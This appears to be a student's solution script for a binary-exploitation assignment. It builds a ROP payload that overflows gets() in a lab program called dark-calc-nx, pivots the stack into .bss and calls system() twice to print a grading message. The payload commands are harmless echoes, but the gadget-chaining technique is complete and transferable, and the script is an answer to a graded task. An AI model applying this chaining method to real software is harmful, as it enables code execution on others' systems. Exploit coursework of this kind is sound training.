#!/usr/bin/env python3
"""Task 3: build the payload for attack/dark-calc-nx (ROP).

dark-calc-nx runs on the real stack (no fixed arena): stack is NX and
ASLR-randomized with fine granularity, so the chain cannot hardcode any
stack address and cannot rely on stack parity.  Layout of the payload
(four lines, read one per gets() call):

  line 1: "42"      -- normal iteration; eval runs and resolves system@plt
  line 2: overflow  -- pop rbp(0x602900); ret to input+28 (lea rbp-0x10;
                       call gets) => gets writes line 3 into .bss at
                       0x6028f0 (write primitive!)
  line 3: "cmd1" + chain A (written to 0x6028f0).  input's tail then runs
                       strcpy(command_buf, 0x6028f0) and leave;ret pivots
                       rsp to 0x602900:
                       ret -> pop rdi(0x602090) -> repz ret -> system(cmd1)
                       (entry rsp=0x602928, ≡8 mod 16 for do_system's movaps)
                       after system returns: pop rbp(0x603000); ret to
                       gets site again => gets writes line 4 to 0x602ff0
  line 4: "cmd2" + chain B (written to 0x602ff0).  Same tail path pivots
                       rsp to 0x603000 and calls system(cmd2)
                       (entry rsp=0x603028, ≡8 mod 16).

The two shell commands print the required message in two pieces:
    echo -n "Hope A will" #    -> "Hope A will" (quotes keep the words,
                                  -n suppresses the newline)
    echo " be your grade!" #   -> " be your grade!" (leading space is
                                  inside the quotes)
so stdout ends up containing "Hope A will be your grade!" verbatim.
'#' comments swallow the padding/chain bytes that follow each command
inside command_buf.  Every value lives at a fixed non-PIE address, and
each system() entry rsp is fixed to ≡8 (mod 16), so the chain is
independent of ASLR and of glibc-internal alignment quirks.
"""
import sys

POP_RDI = 0x401A33    # pop rdi; ret  (unaligned inside __libc_csu_init)
POP_RBP = 0x401768    # pop rbp; ret  (deregister_tm_clones+40)
GETS_SITE = 0x401884  # input+28: lea -0x10(%rbp),%rax; mov %rax,%rdi; call gets
REPZ_RET = 0x401A40   # repz ret (alignment gadget)
SYSTEM = 0x401680     # system@plt
CMD_BUF = 0x602090    # command_buf (filled by input's strcpy)

lines = []

# line 1: benign expression, resolves system's GOT via eval
lines.append(b"42")

# line 2: overflow input()'s frame; pivot rbp to .bss and re-enter gets
line2 = b"A" * 24
line2 += POP_RBP.to_bytes(8, "little")
line2 += (0x602900).to_bytes(8, "little")  # line3 lands at rbp-0x10
line2 += GETS_SITE.to_bytes(8, "little")
assert len(line2) == 48
lines.append(line2)

# line 3 -> .bss 0x6028f0: cmd1 + chain A
cmd1 = b'echo -n "Hope A will" #'
assert len(cmd1) == 23
line3 = cmd1 + b"\x00"                     # [0..23]
line3 += POP_RDI.to_bytes(8, "little")     # [24]
line3 += CMD_BUF.to_bytes(8, "little")     # [32]
line3 += REPZ_RET.to_bytes(8, "little")    # [40]
line3 += SYSTEM.to_bytes(8, "little")      # [48]  entry rsp=0x602928
line3 += POP_RBP.to_bytes(8, "little")     # [56]
line3 += (0x603000).to_bytes(8, "little")  # [64]  line4 lands at rbp-0x10
line3 += GETS_SITE.to_bytes(8, "little")   # [72]
assert len(line3) == 80
lines.append(line3)

# line 4 -> .bss 0x602ff0: cmd2 + chain B
cmd2 = b'echo " be your grade!" #'
assert len(cmd2) == 24
line4 = cmd2                               # [0..23]
line4 += POP_RDI.to_bytes(8, "little")     # [24]
line4 += CMD_BUF.to_bytes(8, "little")     # [32]
line4 += REPZ_RET.to_bytes(8, "little")    # [40]
line4 += SYSTEM.to_bytes(8, "little")      # [48]  entry rsp=0x603028
line4 += (0).to_bytes(8, "little")         # [56]  crash after the message
assert len(line4) == 64
lines.append(line4)

sys.stdout.buffer.write(b"\n".join(lines) + b"\n")
